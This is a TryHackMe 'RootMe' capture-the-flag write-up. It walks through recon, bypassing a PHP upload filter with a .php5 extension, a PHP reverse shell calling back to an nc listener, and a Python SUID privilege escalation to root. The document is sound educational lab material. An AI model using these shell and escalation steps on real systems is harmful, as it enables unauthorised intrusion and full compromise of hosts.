# Writeup — RootMe (PHP Upload Bypass + Python SUID)

[![Room](https://img.shields.io/badge/TryHackMe-RootMe-blue?style=flat-square)](https://tryhackme.com/room/rrootme)
[![Difficulty](https://img.shields.io/badge/Difficulty-Easy-green?style=flat-square)](.)
[![Technique](https://img.shields.io/badge/Technique-Extension_Bypass_+_SUID-orange?style=flat-square)](.)
[![Result](https://img.shields.io/badge/Result-Root_Shell-success?style=flat-square)](.)

## Overview

> A beginner-friendly machine with a PHP file upload bypass and a Python SUID binary. Clean, fast exploitation chain — ideal for internalizing the upload → shell → SUID PrivEsc workflow.

| Field | Value |
|-------|-------|
| **Target OS** | Ubuntu Linux |
| **Entry Point** | PHP file upload — extension filter bypass |
| **PrivEsc Vector** | `/usr/bin/python` SUID binary |
| **Result** | Root shell |

---

## Phase 1 — Reconnaissance

```bash
nmap -sV -sC -A 10.10.x.x
```

**Key findings:**
```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.2p2
80/tcp open  http    Apache httpd 2.4.29
```

---

## Phase 2 — Web Enumeration

```bash
gobuster dir \
  -u http://10.10.x.x \
  -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt \
  -x php,html,txt,js
```

**Findings:**
```
/uploads    (Status: 301)  ← Where uploaded files are stored
/css        (Status: 301)
/js         (Status: 301)
/panel      (Status: 301)  ← Upload form
```

Navigating to `/panel/` reveals a file upload form. Standard `.php` files are blocked by the server filter.

---

## Phase 3 — Extension Bypass

The server checks the file extension but does **not** block all PHP variants. Testing:

| Extension | Result |
|-----------|--------|
| `.php` | ❌ Blocked |
| `.php3` | ❌ Blocked |
| `.php4` | ❌ Blocked |
| `.php5` | ✅ Accepted — executed as PHP |
| `.phtml` | ✅ Accepted |

```bash
# Prepare the reverse shell
cp /usr/share/webshells/php/php-reverse-shell.php shell.php5
nano shell.php5
# Set: $ip = '10.x.x.x';  $port = 4444;
```

```bash
# Start listener
nc -lvnp 4444

# Upload shell.php5 via /panel/
# Trigger it:
curl http://10.10.x.x/uploads/shell.php5
```

**Shell received:**
```
connect to [10.x.x.x] from (UNKNOWN) [10.10.x.x]
$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

---

## Phase 4 — Privilege Escalation (Python SUID)

### Find SUID Binaries

```bash
find / -perm -u=s -type f 2>/dev/null
```

**Notable output:**
```
/usr/bin/python    ← SUID set — runs as root
```

### GTFOBins — Python SUID Exploit

```bash
/usr/bin/python -c 'import os; os.execl("/bin/sh", "sh", "-p")'
```

**The `-p` flag tells sh to preserve the effective UID (root).**

```
# id
uid=33(www-data) gid=33(www-data) euid=0(root) egid=0(root)
# whoami
root
# cat /root/root.txt
THM{...}
```

---

## Findings Summary

| # | Finding | Severity |
|---|---------|----------|
| 1 | File upload filter bypassable via `.php5` extension | 🔴 Critical |
| 2 | Uploaded files publicly accessible and executable | 🔴 Critical |
| 3 | `/usr/bin/python` SUID bit set | 🔴 Critical |

## Key Takeaways

- **GTFOBins** (gtfobins.github.io) is essential — look up any SUID binary there immediately
- Python SUID is one of the most common PrivEsc vectors on Linux CTFs
- Upload bypass: when `.php` is blocked, always try `.php5`, `.phtml`, `.pHp`, `.PhP`
- Gobuster found `/panel/` — without it, the attack surface would have been invisible

---

🌐 [Portfolio](https://ltrujillo96.github.io) · ⚠️ *Educational purposes only — TryHackMe controlled environment*
